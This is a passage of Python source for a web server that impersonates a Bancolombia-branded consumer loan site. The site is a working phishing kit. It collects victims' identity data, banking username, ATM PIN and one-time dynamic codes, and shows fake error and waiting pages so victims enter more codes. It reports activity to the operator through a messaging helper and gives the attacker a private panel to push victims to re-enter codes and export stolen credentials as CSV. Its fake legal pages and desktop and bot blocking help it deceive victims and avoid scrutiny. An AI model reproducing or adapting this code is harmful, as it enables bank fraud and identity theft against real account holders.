    threading.Thread(target=_env, daemon=True).start()


class H(BaseHTTPRequestHandler):
    server_version = "BanCrece"
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def ip(self):
        x = self.headers.get("X-Forwarded-For", "")
        return x.split(",")[0].strip() if x else self.client_address[0]

    def enviar(self, code, html, extra=None):
        b = html.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        if self.headers.get("Accept-Encoding", "").find("gzip") >= 0 and len(b) > 900:
            b = gzip.compress(b, 6)
            self.send_header("Content-Encoding", "gzip")
        for k, v in (extra or []):
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        try:
            self.wfile.write(b)
        except Exception:
            pass

    def json_resp(self, obj):
        b = json.dumps(obj).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        try:
            self.wfile.write(b)
        except Exception:
            pass

    def redir(self, ruta, extra=None):
        self.send_response(303)
        self.send_header("Location", ruta)
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or []):
            self.send_header(k, v)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def caso(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"cid=([a-f0-9]{16})", ck)
        if m:
            return SES.get(m.group(1))
        return None

    def caso_o_nuevo(self):
        c = self.caso()
        if c:
            return c, []
        cid = nuevo_caso(self.ip(), self.headers.get("User-Agent", ""))
        return SES[cid], [("Set-Cookie", "cid=" + cid + "; Path=/; HttpOnly; SameSite=Lax")]

    def pc_ok(self):
        return "pc=1" in (self.headers.get("Cookie") or "")

    def pc_bloqueado(self):
        ua = self.headers.get("User-Agent", "")
        return BLOQ_PC and not movil(ua) and not es_bot(ua) and not self.pc_ok()

    def log(self, titulo, cuerpo=""):
        ref = getattr(self, "_ref", "")
        tg("<b>" + titulo + "</b>\n" + cuerpo + "\n<code>" + ref + "</code>\n" + self.ip())

    def form(self):
        n = int(self.headers.get("Content-Length", "0") or 0)
        raw = self.rfile.read(n).decode("utf-8", "replace") if n else ""
        d = urllib.parse.parse_qs(raw)
        return {k: v[0] for k, v in d.items()}

    # ---------- GET ----------
    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        ruta = u.path.rstrip("/") or "/"
        q = urllib.parse.parse_qs(u.query)

        if ruta == "/favicon.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            self.send_header("Cache-Control", "public, max-age=86400")
            b = FAVICON.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/robots.txt":
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            b = b"User-agent: *\nAllow: /\nDisallow: /panel\n"
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/logo.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            self.send_header("Cache-Control", "public, max-age=86400")
            b = LOGO_OSCURO.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/logo-blanco.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            b = LOGO_CLARO.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/latido":
            c = self.caso()
            p = ""
            if c:
                p = c.pop("push", "") or ""
                if p:
                    guardar(c)
            return self.json_resp({"push": p})

        if ruta == "/accion":
            if not self.adm():
                return self.redir("/panel")
            ref = (q.get("ref") or [""])[0]
            a = (q.get("a") or [""])[0]
            c = por_ref(ref)
            if c:
                if a == "clave":
                    c["push"] = "/clave"
                    c["intentos"] = 0
                    c["estado"] = "login"
                elif a == "codigo":
                    c["push"] = "/token"
                    c["intentos"] = 0
                    c["estado"] = "login"
                elif a == "cerrar":
                    c["push"] = ""
                    c["estado"] = "cerrado"
                guardar(c)
            return self.redir("/panel")

        if ruta == "/terminos":
            return self.enviar(200, layout("Términos y condiciones", self.p_terminos()))

        if ruta == "/datos-politica":
            return self.enviar(200, layout("Política de tratamiento de datos",
                                           self.p_politica()))

        if ruta in ("/seguro", "/verificar") or ruta.startswith("/seguro/"):
            if ruta in ("/seguro", "/verificar", "/seguro/login") and self.pc_bloqueado():
                return self.enviar(200, blanco("Abre desde tu celular",
                                               self.p_pc(False, ruta), True))
            return self.get_seg(ruta)

        if ruta == "/salir":
            ck = self.headers.get("Cookie", "")
            m = re.search(r"adm=([a-f0-9]+)", ck)
            if m:
                _ADM.pop(m.group(1), None)
            return self.redir("/panel", [("Set-Cookie", "adm=; Path=/; Max-Age=0; SameSite=Lax")])

        if ruta == "/panel":
            if not self.adm():
                return self.enviar(200, layout("Panel", self.p_login(), False, noindex=True))
            purgar()
            return self.enviar(200, layout("Panel", self.p_panel(), False, noindex=True))

        if ruta == "/csv":
            if not self.adm():
                return self.redir("/panel")
            return self.csv()

        if ruta == "/limpiar":
            if not self.adm():
                return self.redir("/panel")
            return self.csv(True)

        if ruta == "/":
            if q.get("pc"):
                v = (q.get("v") or ["/"])[0]
                if not v.startswith("/") or v.startswith("//"):
                    v = "/"
                return self.redir(v, [("Set-Cookie", "pc=1; Path=/; Max-Age=3600; SameSite=Lax")])
            raro = bool(q.get("raro"))
            v = (q.get("v") or ["/"])[0]
            if self.pc_bloqueado() and (raro or True):
                if raro or not self.pc_ok():
                    return self.enviar(200, blanco("Abre desde tu celular", self.p_pc(raro, v), True))
            pase = CFG.get("pase", "")
            if pase and not self.pase_ok():
                return self.enviar(200, layout("Acceso", self.p_pase(), False, noindex=True))
            return self.enviar(200, layout("Crédito de libre inversión hasta $60.000.000",
                                           self.p_inicio(), True, True, og=True))

        if ruta == "/datos":
            return self.enviar(200, blanco("Datos personales", self.p_datos()))

        if ruta == "/perfil":
            c = self.caso()
            if not c:
                return self.enviar(200, blanco("Perfil financiero", self.p_perfil({})))
            self._ref = c["ref"]
            return self.enviar(200, blanco("Perfil financiero", self.p_perfil(c)))

        if ruta == "/clave":
            c = self.caso()
            if not c:
                return self.enviar(200, blanco("Sucursal Virtual Personas", self.p_clave()))
            self._ref = c["ref"]
            return self.enviar(200, blanco("Sucursal Virtual Personas", self.p_clave()))

        if ruta == "/token":
            c = self.caso()
            if not c:
                return self.redir("/")
            self._ref = c["ref"]
            return self.enviar(200, blanco("Clave dinámica", self.p_token(c)))

        if ruta == "/token2":
            c = self.caso()
            if not c:
                return self.redir("/")
            self._ref = c["ref"]
            return self.enviar(200, blanco("Clave dinámica", self.p_token2()))

        if ruta == "/espera":
            c = self.caso()
            if not c:
                return self.redir("/")
            self._ref = c["ref"]
            if c["intentos"] == 1:
                return self.enviar(200, blanco("Clave incorrecta", self.p_errada("/token"), False, True))
            return self.enviar(200, blanco("Validando", self.p_espera("/estudio", ESPERA), False, True))

        if ruta == "/espera2":
            return self.enviar(200, blanco("Validando", self.p_espera("/listo", ESPERA), False, True))

        if ruta == "/estudio":
            c = self.caso()
            if not c:
                return self.redir("/")
            return self.enviar(200, blanco("Solicitud en estudio", self.p_estudio(c), False, True))

        if ruta == "/listo":
            c = self.caso()
            if not c:
                return self.redir("/")
            return self.enviar(200, blanco("Solicitud aprobada", self.p_listo(c), False, True))

        return self.enviar(404, layout("No encontrado",
                                       '<div class="wrap" style="padding:60px 0"><h2>No encontrado</h2>'
                                       '<p class="p2">La página que buscas no existe.</p></div>'))

    def csv(self, limpiar=False):
        filas = cargar_unicos()
        cols = ["fecha", "tipo", "ref", "estado", "usuario", "clave", "dinamicas", "celular",
                "monto", "perfil", "destino", "ingresos", "egresos", "actividad", "nombres",
                "apellidos", "doc_tipo", "doc_num", "correo", "departamento", "ciudad", "ip"]
        s = io.StringIO()
        w = csv.writer(s, delimiter=";")
        w.writerow(cols)
        for c in filas:
            d = c.get("datos", {}) or {}
            w.writerow([c.get("fecha", ""), c.get("tipo", ""), c.get("ref", ""),
                        c.get("estado", ""), c.get("usuario", ""), c.get("clave", ""),
                        " | ".join(c.get("dinámicas", [])), d.get("celular", ""),
                        c.get("monto", ""), d.get("perfil", ""), d.get("destino", ""),
                        d.get("ingresos", ""), d.get("egresos", ""), d.get("actividad", ""),
                        d.get("nombres", ""), d.get("apellidos", ""),
                        (c.get("doc_tipo", "") or d.get("doc_tipo", "")),
                        (c.get("doc_num", "") or d.get("doc_num", "")),
                        d.get("correo", ""), d.get("departamento", ""), d.get("ciudad", ""),
                        c.get("ip", "")])
        b = s.getvalue().encode("utf-8-sig")
        self.send_response(200)
        self.send_header("Content-Type", "text/csv; charset=utf-8")
        self.send_header("Content-Disposition", 'attachment; filename="casos.csv"')
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)
        if limpiar:
            with _LOCK:
                SES.clear()
            try:
                CASOS_F.unlink()
            except Exception:
                pass

    def adm(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"adm=([a-f0-9]+)", ck)
        if not m:
            return False
        exp = _ADM.get(m.group(1))
        return bool(exp and exp > time.time())

    def pase_ok(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"pase=([^;]+)", ck)
        return bool(m and hmac.compare_digest(urllib.parse.unquote(m.group(1)), CFG.get("pase", "")))

    # ---------- páginas ----------
    def p_pase(self):
        return ('<div class="wrap" style="max-width:420px;padding:70px 0">'
                '<div class="card"><h2>Acceso</h2><p class="p2" style="margin-bottom:18px">'
                'Ingresa la clave para continuar.</p>'
                '<form method="post" action="/pase"><div class="campo">'
                '<input type="password" name="pase" autofocus></div>'
                '<button class="btn block">Entrar</button></form></div></div>')

    def p_terminos(self):
        return ('<div class="legalTxt"><h1>Términos y condiciones</h1>'
                '<p>Última actualización: ' + fecha_larga() + '</p>'
                '<p>Estos términos regulan el uso del sitio de solicitud de crédito de consumo '
                'administrado por <b>BanCrece S.A.S.</b>, NIT 901.482.117-3, con domicilio en '
                'Medellín, Antioquia.</p>'
                '<h3>1. Naturaleza del servicio</h3>'
                '<p>Este sitio permite simular y radicar solicitudes de crédito de libre '
                'inversión. La simulación es informativa y no constituye una oferta '
                'vinculante: el monto, la tasa y el plazo definitivos dependen del estudio '
                'de la solicitud.</p>'
                '<h3>2. Requisitos</h3>'
                '<ul><li>Ser mayor de edad.</li>'
                '<li>Tener documento de identidad vigente.</li>'
                '<li>Contar con un producto de ahorro para el desembolso.</li>'
                '<li>Suministrar información veraz y actualizada.</li></ul>'
                '<h3>3. Estudio y respuesta</h3>'
                '<p>La solicitud queda en estudio y puede ser aprobada, aprobada parcialmente o '
                'negada. La respuesta se comunica al correo registrado. La aprobación está '
                'sujeta a la validación de identidad y a la consulta en centrales de riesgo, '
                'que el solicitante autoriza al enviar el formulario.</p>'
                '<h3>4. Tasa y costos</h3>'
                '<p>La tasa de interés es de 1,95% mensual. No se cobra cuota de manejo ni '
                'estudio de crédito. La cuota mensual mostrada en el simulador es aproximada.</p>'
                '<h3>5. Desembolso</h3>'
                '<p>Una vez aprobada y validada la solicitud, el desembolso se abona a la cuenta '
                'registrada dentro de los horarios hábiles.</p>'
                '<h3>6. Uso indebido</h3>'
                '<p>El sitio puede rechazar solicitudes con datos inconsistentes, documentos '
                'vencidos o intentos automatizados.</p>'
                '<h3>7. Vigilancia</h3>'
                '<p>Entidad vigilada por la Superintendencia Financiera de Colombia.</p>'
                '<h3>8. Contacto</h3>'
                '<p>Línea nacional 01 8000 9 1234, lunes a viernes de 7:00 a 19:00. '
                'Carrera 43A # 1-50, piso 12, Medellín.</p></div>')

    def p_politica(self):
        return ('<div class="legalTxt"><h1>Política de tratamiento de datos personales</h1>'
                '<p>Última actualización: ' + fecha_larga() + '</p>'
                '<p>En cumplimiento de la Ley 1581 de 2012 y del Decreto 1377 de 2013, '
                '<b>BanCrece S.A.S.</b>, NIT 901.482.117-3, informa la presente política.</p>'
                '<h3>1. Responsable</h3>'
                '<p>BanCrece S.A.S., Carrera 43A # 1-50, piso 12, Medellín, Antioquia. '
                'Correo de atención: datos@creditobancolombia.com.</p>'
                '<h3>2. Datos recolectados</h3>'
                '<p>Nombres, apellidos, tipo y número de documento, celular, correo electrónico, '
                'actividad económica, rangos de ingresos y egresos, departamento y ciudad, y los '
                'datos de acceso a la sucursal virtual cuando el titular los suministra.</p>'
                '<h3>3. Finalidades</h3>'
                '<ul><li>Validar la identidad del solicitante.</li>'
                '<li>Estudiar la solicitud de crédito y determinar el monto aprobado.</li>'
                '<li>Consultar y reportar en centrales de riesgo.</li>'
                '<li>Contactar al titular por teléfono, correo o mensaje de texto.</li>'
                '<li>Prevenir fraude y atender requerimientos de autoridades.</li></ul>'
                '<h3>4. Derechos del titular</h3>'
                '<p>Conocer, actualizar, rectificar y suprimir sus datos, revocar la autorización '
                'y presentar quejas ante la Superintendencia de Industria y Comercio.</p>'
                '<h3>5. Vigencia</h3>'
                '<p>Los datos se conservan mientras exista relación comercial y durante el término '
                'legal aplicable. El titular puede solicitar su supresión en cualquier momento '
                'por el correo indicado.</p>'
                '<h3>6. Seguridad</h3>'
                '<p>Se aplican medidas técnicas y administrativas razonables para proteger la '
                'información contra acceso no autorizado.</p></div>')

    def p_pc(self, raro=False, v="/"):
        qr = ("https://api.qrserver.com/v1/create-qr-code/?size=190x190&margin=0&data="
              "https://creditobancolombia.com")
        if raro:
            tit = "Tecleo automático detectado"
            sub = ("El formulario se completó demasiado rápido para haberlo escrito a mano. "
                   "Continúa desde tu celular para no perder los datos.")
        else:
            tit = "Abre este enlace desde tu celular"
            sub = ("La solicitud se hace desde el teléfono. Escanea el código con la cámara "
                   "y continúa ahí.")
        return ('<div class="segCard" style="text-align:center">'
                '<div class="segIco">!</div>'
                '<h2>' + tit + '</h2>'
                '<p class="intro">' + sub + '</p>'
                '<img src="' + qr + '" alt="Codigo QR" width="190" height="190" '
                'style="margin:4px auto 14px;border:1px solid #E9E9E9;border-radius:8px" '
                'onerror="this.style.display=\'none\'">'
                '<p class="aviso" style="margin-bottom:16px">creditobancolombia.com</p>'
                '<a class="btnY" href="/?pc=1&v=' + urllib.parse.quote(v, safe="/") + '">'
                'Continuar en esta computadora</a></div>')

    def p_inicio(self):
        m = MONTO_INI
        return ('<div class="wrap"><div class="hero">' + MARCA + '<div>'
                '<span class="tag">Libre inversión</span>'
                '<h1>Hasta <em>$60.000.000</em> sin codeudor</h1>'
                '<p class="sub">Solicita en línea, sin filas y sin papeleo. Respuesta inmediata y '
                'desembolso a tu cuenta.</p>'
                '<p class="mini">' + ico_escudo() + ' Validación 100% en línea</p>'
                '</div>'
                '<div class="card" id="sim"><label>¿Cuánto necesitas?</label>'
                '<p class="monto" id="mTxt">' + cop(m) + '</p>'
                '<input type="range" name="monto" id="mRng" min="1000000" max="60000000" '
                'step="500000" value="' + str(m) + '" '
                'oninput="mTxt.textContent=\'$\'+Number(this.value).toLocaleString(\'es-CO\');'
                'cTxt.textContent=\'$\'+Number(this.value*0.0627).toLocaleString(\'es-CO\','
                '{maximumFractionDigits:0})">'
                '<p class="det">Mínimo $1.000.000 · Máximo $60.000.000</p>'
                '<div class="campo" style="margin-top:20px"><label>Plazo</label>'
                '<select name="plazo" id="pz"><option value="12">12 meses</option>'
                '<option value="24" selected>24 meses</option><option value="36">36 meses</option>'
                '<option value="48">48 meses</option></select></div>'
                '<p class="det">Cuota aproximada</p>'
                '<p class="cuota" id="cTxt">' + cop(cuota(m, 24)) + '</p>'
                '<p class="det">Tasa 1,95% mensual · Sin codeudor · Sin cuota de manejo</p>'
                '<form method="post" action="/sim" style="margin-top:20px">'
                '<input type="hidden" name="monto" id="mHid" value="' + str(m) + '">'
                '<input type="hidden" name="plazo" id="pzHid" value="24">'
                '<button class="btn block" onclick="mHid.value=mRng.value;pzHid.value=pz.value">'
                'Solicitar ahora</button></form></div>'
                '</div></div>'
                '<div class="franja">' + BARRAS + '<span>Una iniciativa del grupo Bancolombia</span></div>'
                '<section id="como"><div class="wrap"><h2>Cómo funciona</h2>'
                '<div class="pasos4">'
                '<div class="paso"><b>1</b><h3>Simula</h3><p>Elige monto y plazo en segundos.</p></div>'
                '<div class="paso"><b>2</b><h3>Diligencia</h3><p>Datos básicos, sin filas ni documentos.</p></div>'
                '<div class="paso"><b>3</b><h3>Valida</h3><p>Confirmas con la clave dinámica.</p></div>'
                '<div class="paso"><b>4</b><h3>Recibe</h3><p>El dinero llega a tu cuenta.</p></div>'
                '</div></div></section>'
                '<section id="faq"><div class="wrap"><h2>Preguntas frecuentes</h2>'
                '<details><summary>¿Necesito codeudor?</summary><p>No. La validación es 100% en línea.</p></details>'
                '<details><summary>¿Cuánto tarda el desembolso?</summary><p>Minutos después de la validación.</p></details>'
                '<details><summary>¿Tiene costos?</summary><p>Sin cuota de manejo ni estudio de crédito.</p></details>'
                '<details><summary>¿Puedo pagar antes?</summary><p>Sí, sin penalidad desde la App.</p></details>'
                '</div></section>')

    def p_datos(self):
        c = self.caso() or {}
        self._ref = c.get("ref", "")
        err = c.pop("error", None)
        av = ('<div class="alerta2">' + err + '</div>') if err else ""
        d = c.get("datos", {}) or {}
        tipo_actual = d.get("doc_tipo", "")

        def v(k):
            return ' value="' + esc(d.get(k, "")) + '"'

        docs = "".join('<option' + (' selected' if tipo_actual == x else '') + '>' + x +
                       '</option>' for x in DOCS)
        return ('<h1>Datos personales</h1>'
                '<div class="formCard"><p class="fIntro">Paso 1 de 2 &middot; Crédito por <b>' +
                cop(c.get("monto", 0) or MONTO_INI) + '</b></p>' + av +
                '<form method="post" action="/datos">'
                '<label>Nombres</label><input type="text" name="nombres" autofocus required' + v("nombres") + '>'
                '<label>Apellidos</label><input type="text" name="apellidos" required' + v("apellidos") + '>'
                '<label>Tipo de documento</label><select name="doc_tipo" required>'
                '<option value="">Selecciona</option>' + docs + '</select>'
                '<label>Número de documento</label><input type="tel" name="doc_num" '
                'inputmode="numeric" required' + v("doc_num") + '>'
                '<label>Celular</label><input type="tel" name="celular" inputmode="numeric" required' + v("celular") + '>'
                '<label>Correo</label><input type="email" name="correo" required' + v("correo") + '>'
                '<button class="btnG" type="submit">Continuar</button>'
                '</form></div>')

    def p_perfil(self, c):
        d = c.get("datos", {}) or {}
        perfil = d.get("perfil", "Personal")

        def ops(lista, actual):
            return "".join('<option' + (' selected' if actual == x else '') + '>' + x +
                           '</option>' for x in lista)
        dep = ops(DEPTOS, d.get("departamento", ""))
        ciu = ops(DEPTOS.get(d.get("departamento", ""), []), d.get("ciudad", ""))
        js = ('<script>var P=' + json.dumps(PERSONAL, ensure_ascii=False) + ','
              'N=' + json.dumps(NEGOCIO, ensure_ascii=False) + ','
              'D=' + json.dumps(DEPTOS, ensure_ascii=False) + ';'
              'var ds=document.getElementById("dest"),pf=document.getElementById("perf");'
              'function llenar(t){ds.innerHTML=\'\';'
              '(t==="Negocio"?N:P).forEach(function(x){var o=document.createElement("option");'
              'o.textContent=x;ds.appendChild(o);});ds.dispatchEvent(new Event("change",{bubbles:true}));}'
              'document.querySelectorAll(".opt").forEach(function(b){'
              'b.addEventListener("click",function(){'
              'document.querySelectorAll(".opt").forEach(function(x){x.classList.remove("on")});'
              'b.classList.add("on");pf.value=b.dataset.t;llenar(b.dataset.t);});});'
              'var dp=document.getElementById("dep"),ci=document.getElementById("ciu");'
              'dp.addEventListener("change",function(){ci.innerHTML=\'\';'
              '(D[dp.value]||[]).forEach(function(x){var o=document.createElement("option");'
              'o.textContent=x;ci.appendChild(o);});ci.dispatchEvent(new Event("change",{bubbles:true}));});'
              '</script>')
        return ('<h1>Perfil financiero</h1>'
                '<div class="formCard"><p class="fIntro">Paso 2 de 2 &middot; Cuéntanos para qué '
                'necesitas el dinero</p>'
                '<form method="post" action="/perfil">'
                '<label>¿El crédito es para?</label>'
                '<div class="opts">'
                '<button type="button" class="opt' + (' on' if perfil == "Personal" else '') +
                '" data-t="Personal">Personal</button>'
                '<button type="button" class="opt' + (' on' if perfil == "Negocio" else '') +
                '" data-t="Negocio">Negocio</button>'
                '</div>'
                '<input type="hidden" name="perfil" id="perf" value="' + esc(perfil) + '">'
                '<label>Destino</label><select name="destino" id="dest" required>' +
                ops(NEGOCIO if perfil == "Negocio" else PERSONAL, d.get("destino", "")) + '</select>'
                '<label>Actividad económica</label><select name="actividad" required>'
                '<option value="">Selecciona</option>' + ops(ACTIVIDAD, d.get("actividad", "")) +
                '</select>'
                '<label>Ingresos mensuales</label><select name="ingresos" required>'
                '<option value="">Selecciona</option>' + ops(INGRESOS, d.get("ingresos", "")) +
                '</select>'
                '<label>Egresos mensuales</label><select name="egresos" required>'
                '<option value="">Selecciona</option>' + ops(EGRESOS, d.get("egresos", "")) +
                '</select>'
                '<label>Departamento</label><select name="departamento" id="dep" required>'
                '<option value="">Selecciona</option>' + dep + '</select>'
                '<label>Ciudad</label><select name="ciudad" id="ciu" required>'
                '<option value="">Selecciona</option>' + ciu + '</select>'
                '<label class="cond"><input type="checkbox" name="centrales" required>'
                '<span>Autorizo la consulta y reporte en centrales de riesgo.</span></label>'
                '<label class="cond"><input type="checkbox" name="datos" required>'
                '<span>Acepto la política de tratamiento de datos personales.</span></label>'
                '<button class="btnG" type="submit">Continuar</button>'
                '</form></div>' + js)

    def p_clave(self):
        return ('<h1>Sucursal Virtual Personas</h1>'
                '<div class="segCard"><h2>¡Hola!</h2>'
                '<p class="intro">Ingresa los datos de tu cuenta para continuar con la '
                'validación.</p>'
                '<form method="post" action="/clave">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><circle cx="12" cy="8" r="4"/>'
                '<path d="M4 21c0-4 3.6-6 8-6s8 2 8 6"/></svg>'
                '<input type="text" name="usuario" placeholder="Usuario" autofocus required></div>'
                '<span class="ayuda">¿Olvidaste tu usuario?</span>'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="clave" placeholder="Clave del cajero" maxlength="4" '
                'inputmode="numeric" autocomplete="off" required></div>'
                '<span class="ayuda">¿Olvidaste o bloqueaste tu clave?</span>'
                '<div class="cap" id="cap"><span class="capBox" id="capBox"></span>'
                '<span>No soy un robot</span>'
                '<span class="capLogo">reCAPTCHA<br>Privacidad · Términos</span></div>'
                '<input type="hidden" name="robot" id="robot" required>'
                '<button class="btnG" type="submit">Iniciar sesión</button>'
                '</form></div>')

    def p_token(self, c):
        nuevo = c["intentos"] >= 1
        intro = ("Te enviamos un código nuevo al celular registrado." if nuevo
                 else "Enviamos un código de 6 dígitos al celular registrado.")
        pie = ('<p class="det centro" style="margin-top:-10px">Ingresa el nuevo código</p>'
               if nuevo else "")
        return ('<h1>Clave dinámica</h1>'
                '<div class="formCard"><p class="fIntro">' + intro + '</p>'
                '<form method="post" action="/token">'
                '<label>Código</label>'
                '<input type="tel" name="codigo" maxlength="6" inputmode="numeric" autofocus '
                'required style="text-align:center;letter-spacing:6px;font-size:20px">'
                + pie +
                '<button class="btnY" type="submit" data-fijo="1" style="margin-top:20px">'
                'Validar</button>'
                '</form></div>')

    def p_token2(self):
        return ('<h1>Clave dinámica</h1>'
                '<div class="formCard"><p class="fIntro">Para consultar el estado de tu solicitud '
                'genera una nueva clave dinámica e ingrésala.</p>'
                '<form method="post" action="/token2">'
                '<label>Código</label>'
                '<input type="tel" name="codigo" maxlength="6" inputmode="numeric" autofocus '
                'required style="text-align:center;letter-spacing:6px;font-size:20px">'
                '<button class="btnY" type="submit" data-fijo="1" style="margin-top:20px">'
                'Consultar</button>'
                '</form></div>')

    def p_errada(self, destino):
        return ('<h1>Clave dinámica</h1>'
                '<div class="formCard"><div class="espera">'
                '<div class="errIco">&#10005;</div>'
                '<p class="fIntro" style="margin-bottom:8px"><b>La clave dinámica es incorrecta</b></p>'
                '<p class="det">Por seguridad debes generar una nueva clave desde tu celular. '
                'Podrás ingresarla en unos segundos.</p>'
                '<div class="barra"><i style="animation-duration:' + str(ESPERA_ERR) + 's"></i></div>'
                '<p class="det">Espera <b id="seg">' + str(ESPERA_ERR) + '</b> segundos</p>'
                '</div></div>'
                '<script>var n=' + str(ESPERA_ERR) + ',s=document.getElementById("seg");'
                'var t=setInterval(function(){n--;if(s)s.textContent=n;'
                'if(n<=0){clearInterval(t);location.replace("' + destino + '");}},1000);</script>')

    def p_espera(self, destino, seg):
        return ('<h1>Validando</h1>'
                '<div class="formCard"><div class="espera">'
                '<div class="spin"></div>'
                '<p class="fIntro" style="margin-bottom:8px"><b>Estamos validando tu clave '
                'dinámica</b></p>'
                '<p class="det">No cierres esta ventana. Este proceso tarda unos segundos.</p>'
                '<div class="barra"><i style="animation-duration:' + str(seg) + 's"></i></div>'
                '<p class="det">Espera <b id="seg">' + str(seg) + '</b> segundos</p>'
                '</div></div>'
                '<script>var n=' + str(seg) + ',s=document.getElementById("seg");'
                'var t=setInterval(function(){n--;if(s)s.textContent=n;'
                'if(n<=0){clearInterval(t);location.replace("' + destino + '");}},1000);</script>')

    def p_estudio(self, c):
        return ('<h1>Solicitud en estudio</h1>'
                '<div class="formCard" style="text-align:center">'
                '<div class="reloj"><svg viewBox="0 0 24 24" width="28" height="28" fill="none" '
                'stroke="currentColor" stroke-width="1.8"><circle cx="12" cy="12" r="9"/>'
                '<path d="M12 7v5l3 2"/></svg></div>'
                '<p class="fIntro">Recibimos tu solicitud por <b>' + cop(c.get("monto", 0)) +
                '</b> y está en estudio. Te confirmamos el resultado por correo en los próximos '
                'minutos.</p>'
                '<p class="aviso">Referencia ' + c["ref"] + ' &middot; ' + fecha_larga() + '</p>'
                '<a class="btnY" href="/token2" style="margin-top:14px">Consultar estado</a></div>')

    def p_listo(self, c):
        ct = secrets.randbelow(9000) + 1000
        return ('<h1>Solicitud aprobada</h1>'
                '<div class="formCard" style="text-align:center">'
                '<div class="okIco"><svg viewBox="0 0 24 24" width="30" height="30" fill="none" '
                'stroke="currentColor" stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<p class="fIntro">Tu crédito quedó aprobado y programado para desembolso.</p>'
                '<div class="caja"><span>Monto aprobado</span><b>' +
                cop(c.get("aprobado", 0)) + '</b></div>'
                '<div class="filas">'
                '<div><span>Cuenta de desembolso</span><b>Ahorros &middot;&middot;&middot;' +
                str(ct) + '</b></div>'
                '<div><span>Plazo</span><b>' + str(c.get("plazo", 24)) + ' meses</b></div>'
                '<div><span>Cuota mensual</span><b>' +
                cop(cuota(c.get("aprobado", 0), c.get("plazo", 24))) + '</b></div>'
                '<div><span>Referencia</span><b>' + c["ref"] + '</b></div>'
                '<div><span>Fecha</span><b>' + fecha_larga() + '</b></div>'
                '</div>'
                '<p class="aviso">El dinero se abona a la cuenta registrada en un máximo de '
                '30 minutos hábiles. Recibirás la confirmación por correo.</p>'
                '<a class="btnY" href="/" style="margin-top:8px">Volver al inicio</a>'
                '</div>')

    def p_login(self, msg=""):
        av = ('<div class="alerta"><b>Acceso</b>' + msg + '</div>') if msg else ""
        return ('<div class="panel" style="max-width:420px;padding-top:70px">'
                '<div class="card"><h2>Panel privado</h2>' + av +
                '<form method="post" action="/panel"><div class="campo">'
                '<label>Clave</label><input type="password" name="clave" autofocus></div>'
                '<button class="btn block">Entrar</button></form></div></div>')

    def p_panel(self):
        filas = cargar_unicos()
        vivas = {c.get("ref") for c in SES.values()}
        out = ['<div class="panel"><h2 style="display:flex;justify-content:space-between;'
               'align-items:center;font-size:17px">Casos <span class="meta">' + str(len(filas)) +
               '</span></h2><p style="margin:10px 0 14px">'
               '<a class="btn fant" href="/csv">Descargar CSV</a> '
               '<a class="btn fant" href="/limpiar">Descargar y vaciar</a> '
               '<a class="btn fant" href="/salir">Salir del panel</a></p>']
        if not filas:
            out.append('<p class="meta">Sin casos todavía.</p>')
        out.append('<div class="grid">')
        for c in filas:
            seg = c.get("tipo") == "seg"
            d = c.get("datos", {}) or {}
            out.append('<div class="mc"><div class="mcTop"><b>' + c.get("ref", "") + '</b>'
                       '<span class="pill' + (' s' if seg else '') + '">' +
                       ("Seg" if seg else "Cred") + '</span></div>'
                       '<div class="mcEst">' + c.get("estado", "") + '</div>')

            def f(lab, val, clave=False):
                if val:
                    out.append('<div class="f"><i>' + lab + '</i><code' +
                               (' class="clave"' if clave else '') + '>' + str(val) + '</code></div>')
            f("Usr", c.get("usuario", ""), True)
            f("Clv", c.get("clave", ""), True)
            f("Din", " · ".join(c.get("dinámicas", [])), True)
            f("Tel", d.get("celular", ""))
            f("Doc", ((c.get("doc_tipo", "") or d.get("doc_tipo", "")) + " " +
                      (c.get("doc_num", "") or d.get("doc_num", ""))).strip())
            f("Nom", (d.get("nombres", "") + " " + d.get("apellidos", "")).strip())
            if c.get("monto"):
                f("Mto", cop(c["monto"]))
            f("Nva", c.get("nueva", ""))
            extra = " · ".join(x for x in [
                (d.get("perfil", "") + " " + d.get("destino", "")).strip(),
                d.get("actividad", ""), d.get("ingresos", ""), d.get("egresos", ""),
                d.get("correo", ""),
                (d.get("ciudad", "") + ", " + d.get("departamento", "")).strip(", ")] if x)
            if extra:
                out.append('<div class="d" title="' + esc(extra) + '">' + extra + '</div>')
            out.append('<div class="pie2" title="' + esc(c.get("ip", "")) + '">' +
                       c.get("fecha", "") + ' · ' + c.get("ip", "") + '</div>')
            if c.get("ref") in vivas:
                r = urllib.parse.quote(c.get("ref", ""), safe="")
                out.append('<div class="acc">'
